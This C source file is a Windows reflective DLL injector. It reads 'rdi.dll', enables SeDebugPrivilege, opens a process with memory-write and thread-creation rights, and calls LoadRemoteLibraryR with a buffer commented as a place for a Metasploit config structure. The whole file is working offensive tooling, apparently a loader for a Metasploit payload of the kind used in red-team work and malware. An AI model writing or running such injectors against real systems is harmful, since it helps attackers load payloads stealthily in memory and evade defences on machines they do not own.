#include <windows.h>
#include <stdio.h>
#include "LoadLibraryR.h"

int main(){
    HANDLE hFile          = NULL;
	HANDLE hModule        = NULL;
	HANDLE hProcess       = NULL;
	HANDLE hToken         = NULL;
	LPVOID lpBuffer       = NULL;
	DWORD dwLength        = 0;
	DWORD dwBytesRead     = 0;
	DWORD dwProcessId     = 0;
	TOKEN_PRIVILEGES priv = {0};

	// Our Reflected DLL
	char * cpDllFile  = "rdi.dll";
	do
	{

	// Current PID
    dwProcessId = GetCurrentProcessId();
	LOGGING("[*] Current ReflectedLoader name: %s\r\n", ReflectiveLoaderNameStr);
	LOGGING("[*] Current PID: %d\r\n", dwProcessId);

    // Memory allocation in current process for our DLL
	hFile = CreateFileA(cpDllFile, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	dwLength = GetFileSize( hFile, NULL );
	lpBuffer = HeapAlloc( GetProcessHeap(), 0, dwLength );
	LOGGING("[*] Heap Buffer: 0x%p\r\n", lpBuffer);
	ReadFile( hFile, lpBuffer, dwLength, &dwBytesRead, NULL );

	if( OpenProcessToken( GetCurrentProcess(), 
							TOKEN_ADJUST_PRIVILEGES | 
							TOKEN_QUERY, 
							&hToken ) )
	{
		priv.PrivilegeCount           = 1;
		priv.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;


		if( LookupPrivilegeValue( NULL, SE_DEBUG_NAME, &priv.Privileges[0].Luid ) )
			AdjustTokenPrivileges( hToken, FALSE, &priv, 0, NULL, NULL );

			CloseHandle( hToken );
	}

	hProcess = OpenProcess( PROCESS_CREATE_THREAD | 
							PROCESS_QUERY_INFORMATION | 
							PROCESS_VM_OPERATION | 
							PROCESS_VM_WRITE | 
							PROCESS_VM_READ, 
							FALSE, 
							dwProcessId );

	if( !hProcess )
		BREAK_WITH_ERROR( "Failed to open the target process" );

const char config_bytes[] = {
    // Metasploit config structure here
    0x00
};

		
    // Invoke LoadRemoteLibraryR
	// hModule = LoadRemoteLibraryR( hProcess, lpBuffer, dwLength, NULL );
	hModule = LoadRemoteLibraryR( hProcess, lpBuffer, dwLength, config_bytes );
	if( !hModule )
		BREAK_WITH_ERROR( "Failed to inject the DLL" );

	LOGGING( "[+] Injected the '%s' DLL into process %d.", cpDllFile, dwProcessId );

    // Wait for LoadRemoteLibraryR
	WaitForSingleObject( hModule, -1 );
	MessageBoxA( NULL, "Done!", "injector.exe", MB_OK );
	} while( 0 );

	if( lpBuffer )
		HeapFree( GetProcessHeap(), 0, lpBuffer );

	if( hProcess )
		CloseHandle( hProcess );

    return 0;
}